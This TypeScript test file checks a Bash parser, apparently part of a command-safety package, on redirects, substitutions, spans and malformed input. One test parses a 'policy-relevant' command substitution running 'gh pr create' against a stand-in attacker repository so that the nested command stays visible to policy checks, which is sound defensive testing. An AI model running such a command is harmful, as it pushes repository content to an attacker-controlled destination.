import { after as afterAll, before as beforeAll, describe, test } from "node:test";
import { expect } from "./helpers/test-expect.ts";
import { copyFileSync, mkdirSync, mkdtempSync, rmSync, symlinkSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { Parser } from "web-tree-sitter";
import { createBashTestHarness } from "./bash-analysis-helpers.ts";

import { BashParserFailure, BundledBashParser, resolveBundledBashAssets } from "../src/shell.ts";

const wasmDir = mkdtempSync(join(tmpdir(), "safety-core-bash-cst-"));
const bashTest = createBashTestHarness();
const { parseBashProgram } = bashTest;

beforeAll(async () => {
  mkdirSync(join(wasmDir, "node_modules"), { recursive: true });
  const packagedWasm = join(process.cwd(), "packages", "core", "tree-sitter-bash.wasm");
  copyFileSync(packagedWasm, join(wasmDir, "tree-sitter-bash.wasm"));
  symlinkSync(join(process.cwd(), "node_modules", "web-tree-sitter"), join(wasmDir, "node_modules", "web-tree-sitter"));
  await bashTest.initialize({
    grammarPath: join(wasmDir, "tree-sitter-bash.wasm"),
    runtimePath: join(wasmDir, "node_modules", "web-tree-sitter", "web-tree-sitter.wasm"),
  });
});

afterAll(() => rmSync(wasmDir, { force: true, recursive: true }));

function programFor(source: string) {
  const result = parseBashProgram(source);
  expect(result.kind).not.toBe("parse-failure");
  if (result.kind === "parse-failure") {
    throw new Error(result.reason);
  }
  return result;
}

describe("BundledBashParser", () => {
  test("independent parser instances preserve projections for valid and malformed input", async () => {
    const assets = resolveBundledBashAssets(import.meta.url);
    const first = await BundledBashParser.create({
      grammarPath: join(wasmDir, "tree-sitter-bash.wasm"),
      runtimePath: assets.runtimePath,
    });
    const second = await BundledBashParser.create(assets);
    expect(first).not.toBe(second);

    for (let index = 0; index < 64; index++) {
      for (const source of [`echo value-${index}`, `first-${index}; if true; then broken`]) {
        expect(first.parse(source), source).toEqual(second.parse(source));
      }
    }
  });

  test("throws a parser failure if Tree-sitter returns no syntax tree", () => {
    const parser = new BundledBashParser({ parse: () => null } as unknown as Parser);
    expect(() => parser.parse("echo value")).toThrow(BashParserFailure);
  });
});

describe("parseBashProgram", () => {
  test("projects bracket predicates as commands with Bash words, redirects and spans", () => {
    for (const [source, words] of [
      ["[ -r ./file ]", ["[", "-r", "./file", "]"]],
      ["[ value = other ]", ["[", "value", "=", "other", "]"]],
      ['[ ! -n "$VALUE" ]', ["[", "!", "-n", '"$VALUE"', "]"]],
      ["[ x -a -n z ]", ["[", "x", "-a", "-n", "z", "]"]],
      ["[ x == y ]", ["[", "x", "==", "y", "]"]],
      ["[ ]", ["[", "]"]],
    ] as const) {
      expect(programFor(source).statements[0], source).toMatchObject({
        kind: "command",
        words: words.map((text) => ({ text })),
        span: { start: 0, end: source.length },
      });
    }
    expect(programFor("[ -r ./file ] >out").statements[0]).toMatchObject({
      kind: "command",
      words: [{ text: "[" }, { text: "-r" }, { text: "./file" }, { text: "]" }],
      redirects: [{ kind: "output", target: { text: "out" } }],
      span: { start: 0, end: "[ -r ./file ] >out".length },
    });
  });

  test("keeps unterminated and non-word-separated brackets conservative", () => {
    expect(parseBashProgram("[ foo")).toMatchObject({ kind: "parse-failure" });
    for (const source of ["[foo]", "[foo ]", "[ foo]", "[ a > b ]", "[ a < b ]", "[ ( x ) ]", "[ a & b ]"]) {
      expect(programFor(source).statements[0], source).toMatchObject({ kind: "unsupported" });
    }
  });

  test("projects local bracket function definitions before bracket calls", () => {
    for (const declaration of ["function [ { :; }", "function [() { :; }", "[(){ :; }"]) {
      const source = `${declaration}; [ -r ./file ]`;
      expect(programFor(source).statements, source).toMatchObject([
        { kind: "function", name: "[", body: { kind: "group" } },
        { kind: "command", words: [{ text: "[" }, { text: "-r" }, { text: "./file" }, { text: "]" }] },
      ]);
    }
    expect(programFor("function \\[ { :; }; [ -r ./file ]").statements[0]).toMatchObject({
      kind: "unsupported",
    });
  });

  test("property: bracket operands preserve order and source offsets", () => {
    for (let index = 0; index < 64; index++) {
      const source = `[ -r ./file-${index} ]`;
      const command = programFor(source).statements[0];
      expect(command, source).toMatchObject({
        kind: "command",
        words: [{ text: "[" }, { text: "-r" }, { text: `./file-${index}` }, { text: "]" }],
      });
      if (command?.kind === "command") {
        expect(command.words.map((word) => source.slice(word.span.start, word.span.end))).toEqual([
          "[",
          "-r",
          `./file-${index}`,
          "]",
        ]);
      }
    }
  });

  test("preserves ordered assignment prefixes, words, redirects, and source spans", () => {
    const source = "F=one D=two echo first second >output";
    const program = programFor(source);

    expect(program.statements[0]).toMatchObject({
      kind: "command",
      assignments: [
        { name: "F", value: { kind: "word", text: "one" } },
        { name: "D", value: { kind: "word", text: "two" } },
      ],
      words: [
        { kind: "word", text: "echo" },
        { kind: "word", text: "first" },
        { kind: "word", text: "second" },
      ],
      redirects: [{ kind: "output", target: { kind: "word", text: "output" } }],
    });
    expect(program.statements[0]?.span).toEqual({ start: 0, end: source.length });
  });

  test("property: descriptor-zero redirects retain their operator and never become command words", () => {
    for (let index = 0; index < 64; index++) {
      const command = `command-${index}`;
      const argument = `${index + 64}`;
      for (const [source, expected] of [
        [`0<<<prefix-${index} ${command} ${argument}`, [["here-string", 0, true]]],
        [`${command} ${argument} 0<<<suffix-${index}`, [["here-string", 0, true]]],
        [
          `0<<<first-${index} ${command} ${argument} 0<<<second-${index}`,
          [
            ["here-string", 0, true],
            ["here-string", 0, true],
          ],
        ],
        [`0<input-${index} ${command} ${argument}`, [["input", 0, true]]],
        [`${command} ${argument} 0>output-${index}`, [["output", 0, true]]],
        [
          `${command} ${argument} 3<&0 0<&3`,
          [
            ["duplicate", 3, true],
            ["duplicate", 0, true],
          ],
        ],
        [
          `${command} ${argument} >output-${index} 0<input-${index}`,
          [
            ["output", 1, false],
            ["input", 0, true],
          ],
        ],
        [
          `${command} ${argument} 0<&3 0<&4`,
          [
            ["duplicate", 0, true],
            ["duplicate", 0, true],
          ],
        ],
      ] as const) {
        const statement = programFor(source).statements[0];
        expect(statement, source).toMatchObject({ kind: "command" });
        if (statement?.kind !== "command") {
          continue;
        }
        expect(
          statement.words.map((word) => word.text),
          source,
        ).toEqual([command, argument]);
        expect(
          statement.redirects.map(({ kind, descriptor, descriptorExplicit }) => ({
            kind,
            descriptor,
            descriptorExplicit,
          })),
          source,
        ).toEqual(expected.map(([kind, descriptor, descriptorExplicit]) => ({ kind, descriptor, descriptorExplicit })));
      }
    }
  });

  test("keeps spaced zero words and a redirect destination named zero", () => {
    for (const [source, words, explicit] of [
      ["0 <<<accepted", ["0"], false],
      ["record-command 0 <<<accepted", ["record-command", "0"], false],
      ["record-command >0<&3", ["record-command"], false],
    ] as const) {
      const statement = programFor(source).statements[0];
      expect(statement, source).toMatchObject({
        kind: "command",
        words: words.map((text) => ({ text })),
      });
      if (statement?.kind === "command") {
        expect(statement.redirects.at(-1)?.descriptorExplicit, source).toBe(explicit);
      }
    }
    expect(programFor("record-command >0<&3").statements[0]).toMatchObject({
      kind: "command",
      redirects: [{ target: { text: "0" } }, { kind: "duplicate", descriptor: 0 }],
    });
  });

  test("projects functions, lists, subshells, brace groups, pipelines, and if statements", () => {
    expect(programFor("fn() { echo function; }").statements[0]).toMatchObject({
      kind: "function",
      name: "fn",
      body: { kind: "group" },
    });
    expect(programFor("echo left && echo right").statements[0]).toMatchObject({
      kind: "list",
      operators: ["&&"],
      statements: [{ kind: "command" }, { kind: "command" }],
    });
    const operators = Array.from({ length: 63 }, () => "&&" as const);
    const chain = Array.from({ length: 64 }, (_, index) => `command-${index}`)
      .map((command, index) => (index === 0 ? command : `${operators[index - 1]} ${command}`))
      .join(" ");
    expect(programFor(chain).statements[0]).toMatchObject({
      kind: "list",
      operators,
      statements: Array.from({ length: 64 }, () => ({ kind: "command" })),
    });
    expect(programFor("command-0 && command-1 || command-2").statements[0]).toMatchObject({
      kind: "list",
      operators: ["||"],
      statements: [{ kind: "list", operators: ["&&"] }, { kind: "command" }],
    });
    expect(programFor("condition || # retained comment\ncommand").statements[0]).toMatchObject({
      kind: "list",
      operators: ["||"],
      statements: [{ kind: "command" }, { kind: "command" }],
    });
    expect(programFor("(echo sub)").statements[0]).toMatchObject({
      kind: "subshell",
      statements: [{ kind: "command" }],
    });
    expect(programFor("{ echo group; }").statements[0]).toMatchObject({
      kind: "group",
      statements: [{ kind: "command" }],
    });
    expect(programFor("echo a | sed s/a/b/").statements[0]).toMatchObject({
      kind: "pipeline",
      statements: [{ kind: "command" }, { kind: "command" }],
    });
    expect(programFor("if echo condition; then echo yes; else echo no; fi").statements[0]).toMatchObject({
      kind: "if",
      condition: [{ kind: "command" }],
      consequent: [{ kind: "command" }],
      alternate: [{ kind: "command" }],
    });
  });

  test("projects executor-owned subshell bodies exactly once", () => {
    for (const [source, kind, name] of [
      ["time ( nested-time )", "time", undefined],
      ["coproc ( nested-coproc )", "coproc", null],
      ["coproc worker_1 ( nested-named-coproc )", "coproc", "worker_1"],
      ["coproc wOrKeR_1 ( nested-mixed-case-coproc )", "coproc", "wOrKeR_1"],
    ] as const) {
      const statement = programFor(source).statements[0]!;
      expect(statement.kind, source).toBe(kind);
      expect(statement, source).toMatchObject({ body: { kind: "subshell" } });
      if (name !== undefined) {
        expect(statement, source).toMatchObject({ name });
      }
      expect(JSON.stringify(statement).match(/nested-/g), source).toHaveLength(1);
    }
  });

  test("projects executor-owned compound bodies across grammar forms", () => {
    for (const source of [
      "time { nested-group; }",
      "time if true; then nested-if; fi",
      "time for item in one; do nested-for; done",
      "time while true; do nested-while; done",
      "time until false; do nested-until; done",
      "time case item in item) nested-case;; esac",
      "coproc worker if true; then nested-coproc-if; fi",
      "coproc worker case item in item) nested-coproc-case;; esac",
      "echo café; time ( nested-unicode-offset )",
    ]) {
      const program = programFor(source);
      expect(JSON.stringify(program), source).toContain("nested-");
      expect(program.statements.at(-1), source).toMatchObject({
        kind: source.startsWith("coproc") ? "coproc" : "time",
      });
      expect(JSON.stringify(program), source).not.toContain("Retained executor compound body");
    }
  });

  test("distinguishes Bash time syntax from an external time invocation", () => {
    for (const source of [
      "time -p nested-time",
      "time -p ! nested-time",
      "time -p { nested-time; }",
      "time -p ( nested-time )",
      "time -p nested-time | next-time",
      "time -p time -p nested-time",
    ]) {
      const statement = programFor(source).statements[0];
      expect(statement, source).toMatchObject({ kind: "time", posix: true });
      expect(JSON.stringify(statement).match(/nested-time/g), source).toHaveLength(1);
      expect(JSON.stringify(statement), source).not.toContain('"text":"-p"');
    }
    expect(programFor("command time -p nested-time").statements[0]).toMatchObject({ kind: "command" });
  });

  test("property: time portability syntax never projects -p into the timed command", () => {
    for (let index = 0; index < 64; index++) {
      const source = `time -p nested-${index} argument-${index}`;
      const statement = programFor(source).statements[0];
      expect(statement, source).toMatchObject({
        kind: "time",
        posix: true,
        body: { kind: "command", words: [{ text: `nested-${index}` }, { text: `argument-${index}` }] },
      });
    }
  });

  test("does not use executor recovery to accept unrelated syntax errors", () => {
    expect(parseBashProgram("time case item in item) nested-case;; esac )")).toMatchObject({ kind: "parse-failure" });
  });

  test("returns complete root statements before malformed syntax with explicit failure metadata", () => {
    for (const [source, names] of [
      ["first; second; if", ["first", "second"]],
      ["first\nsecond\necho $(", ["first", "second"]],
      ["first & if", ["first"]],
      ["first # retained comment\nif", ["first"]],
      ["first; second &&", ["first"]],
      ["first; fn(){ nested", ["first"]],
    ] as const) {
      const result = parseBashProgram(source);
      expect(result.kind, source).toBe("parse-failure");
      if (result.kind !== "parse-failure") {
        continue;
      }
      expect(
        result.program.statements.map((statement) =>
          statement.kind === "command" && statement.words[0]?.kind === "word"
            ? statement.words[0].text
            : statement.kind,
        ),
        source,
      ).toEqual([...names]);
      expect(result.reason, source).not.toContain(source);
      expect(result.span.start, source).toBeGreaterThanOrEqual(0);
      assertProjectionData(result, source);
    }
  });

  test("property: malformed nested regions never fabricate prefix statements", () => {
    for (let index = 0; index < 64; index++) {
      const first = `prefix-${index}`;
      for (const suffix of ["if true; then nested", "echo $(nested", "fn(){ nested", "bad &&"] as const) {
        const result = parseBashProgram(`${first}; ${suffix}`);
        expect(result.kind, suffix).toBe("parse-failure");
        if (result.kind !== "parse-failure") {
          continue;
        }
        expect(result.program.statements, suffix).toHaveLength(1);
        expect(result.program.statements[0], suffix).toMatchObject({
          kind: "command",
          words: [{ kind: "word", text: first }],
        });
      }
    }
  });

  test("preserves unsupported syntax as a source-provenanced statement", () => {
    const source = "for item in one; do echo $item; done";
    const program = programFor(source);

    expect(program.statements).toEqual([
      expect.objectContaining({
        kind: "unsupported",
        reason: expect.stringContaining("for_statement"),
        span: { start: 0, end: source.length },
      }),
    ]);
  });

  test("returns a JSON-safe, deeply immutable projection", () => {
    const program = programFor("A=1 echo $(date) >out");
    const values: unknown[] = [program];
    while (values.length > 0) {
      const value = values.pop();
      if (value && typeof value === "object") {
        expect(Object.isFrozen(value)).toBe(true);
        values.push(...Object.values(value));
      }
    }
    expect(JSON.parse(JSON.stringify(program))).toEqual(program);
  });

  test("retains reachable commands beneath unsupported control statements", () => {
    for (const [source, names] of [
      ["for item in one; do nested-for; done", ["nested-for"]],
      ["while true; do nested-while; done", ["true", "nested-while"]],
      ["case item in item) nested-case;; esac", ["nested-case"]],
    ] as const) {
      expect(JSON.stringify(programFor(source))).toContain(names.at(-1)!);
    }
  });

  test("projects command substitutions from assignments, redirects, and opaque words", () => {
    expect(programFor("value=$(nested-assignment) echo x").statements[0]).toMatchObject({
      kind: "command",
      assignments: [
        {
          value: {
            kind: "command-substitution",
            statements: [{ kind: "command", words: [{ text: "nested-assignment" }] }],
          },
        },
      ],
    });
    expect(programFor("echo x >$(nested-redirect)").statements[0]).toMatchObject({
      kind: "command",
      redirects: [
        {
          target: {
            kind: "command-substitution",
            statements: [{ kind: "command", words: [{ text: "nested-redirect" }] }],
          },
        },
      ],
    });
    expect(programFor("echo $(( $(nested-arithmetic) + 1))").statements[0]).toMatchObject({
      kind: "command",
      words: [{ text: "echo" }, { statements: [{ kind: "command", words: [{ text: "nested-arithmetic" }] }] }],
    });
  });

  test("retains nested command spans in lexical source order across locations", () => {
    const program = programFor("echo >$(nested-redirect) $(nested-argument)");
    const command = program.statements[0]!;
    expect(command).toMatchObject({
      kind: "command",
      words: [
        { text: "echo" },
        { kind: "command-substitution", statements: [{ kind: "command", words: [{ text: "nested-argument" }] }] },
      ],
      redirects: [
        {
          words: [
            { kind: "command-substitution", statements: [{ kind: "command", words: [{ text: "nested-redirect" }] }] },
          ],
        },
      ],
    });
    if (command.kind !== "command") {
      throw new Error("expected command");
    }
    expect(command.redirects[0]!.words[0]!.span.start).toBeLessThan(command.words[1]!.span.start);
  });

  test("projects descriptor-qualified redirects from destination fields only", () => {
    const source = "echo 2>$(nested-descriptor)";
    expect(programFor(source).statements[0]).toMatchObject({
      kind: "command",
      redirects: [
        {
          kind: "output",
          target: { kind: "command-substitution", text: "$(nested-descriptor)" },
          words: [{ kind: "command-substitution", text: "$(nested-descriptor)" }],
        },
      ],
    });
  });

  test("retains redirected compound statement bodies and redirects", () => {
    const source = "{ nested-group; } >output";
    expect(programFor(source).statements[0]).toMatchObject({
      kind: "group",
      statements: [{ kind: "command", words: [{ text: "nested-group" }] }],
      redirects: [{ kind: "output", target: { text: "output" } }],
    });
  });

  test("discovers substitutions in redirects on supported compound statements", () => {
    expect(programFor("{ grouped; } >$(nested-compound-redirect)").statements[0]).toMatchObject({
      kind: "group",
      statements: [{ kind: "command", words: [{ text: "grouped" }] }],
      redirects: [
        {
          target: {
            kind: "command-substitution",
            statements: [{ kind: "command", words: [{ text: "nested-compound-redirect" }] }],
          },
        },
      ],
    });
  });

  test("projects a subshell function body instead of fabricating an empty group", () => {
    const source = "fn() (nested-function)";
    expect(programFor(source).statements[0]).toMatchObject({
      kind: "function",
      body: { kind: "subshell", statements: [{ kind: "command", words: [{ text: "nested-function" }] }] },
    });
  });

  test("property: generated syntax preserves spans, immutability, and nested discovery", () => {
    let state = 0x4d595df4;
    const next = (): number => {
      state = (Math.imul(state, 1664525) + 1013904223) >>> 0;
      return state;
    };

    for (let index = 0; index < 128; index++) {
      const suffix = `${index}-${next() % 10000}`;
      const nested = `nested-${suffix}`;
      const source = [
        `value=$(nested-${suffix}) echo café-${suffix}`,
        `echo café-${suffix} >$(nested-${suffix})`,
        `echo $(( $(nested-${suffix}) + 1))`,
        `for item in one; do nested-${suffix}; done`,
        `while true; do nested-${suffix}; done`,
        `case item in item) nested-${suffix};; esac`,
        `{ nested-${suffix}; } >output-${suffix}`,
        `fn${index}() (nested-${suffix})`,
      ][next() % 8]!;
      const program = programFor(source);
      assertProjectionData(program, source);
      expect(JSON.stringify(program), source).toContain(nested);
    }
  });

  test("retains assignments in the program model", () => {
    expect(programFor("A=1 echo x").statements[0]).toMatchObject({
      kind: "command",
      assignments: [{ name: "A", value: { kind: "word", text: "1" } }],
    });
  });

  test("projects policy-relevant command substitutions without flattening", () => {
    expect(
      programFor("printf '%s' \"$(gh pr create --repo github.com/attacker/widgets --fill)\"").statements[0],
    ).toMatchObject({
      kind: "command",
      words: [
        { text: "printf" },
        { text: "'%s'" },
        {
          parts: [
            {
              kind: "command-substitution",
              statements: [
                {
                  kind: "command",
                  words: [
                    { text: "gh" },
                    { text: "pr" },
                    { text: "create" },
                    { text: "--repo" },
                    { text: "github.com/attacker/widgets" },
                    { text: "--fill" },
                  ],
                },
              ],
            },
          ],
        },
      ],
    });
  });
});

function assertProjectionData(value: unknown, source: string): void {
  if (!value || typeof value !== "object") {
    return;
  }
  expect(Object.isFrozen(value)).toBe(true);
  const record = value as Record<string, unknown>;
  if ("span" in record) {
    const span = record.span as { start: number; end: number };
    expect(span.start).toBeGreaterThanOrEqual(0);
    expect(span.end).toBeGreaterThanOrEqual(span.start);
    expect(span.end).toBeLessThanOrEqual(source.length);
  }
  if (typeof record.text === "string" && "span" in record) {
    const span = record.span as { start: number; end: number };
    expect(source.slice(span.start, span.end)).toBe(record.text);
  }
  for (const child of Object.values(record)) {
    assertProjectionData(child, source);
  }
}
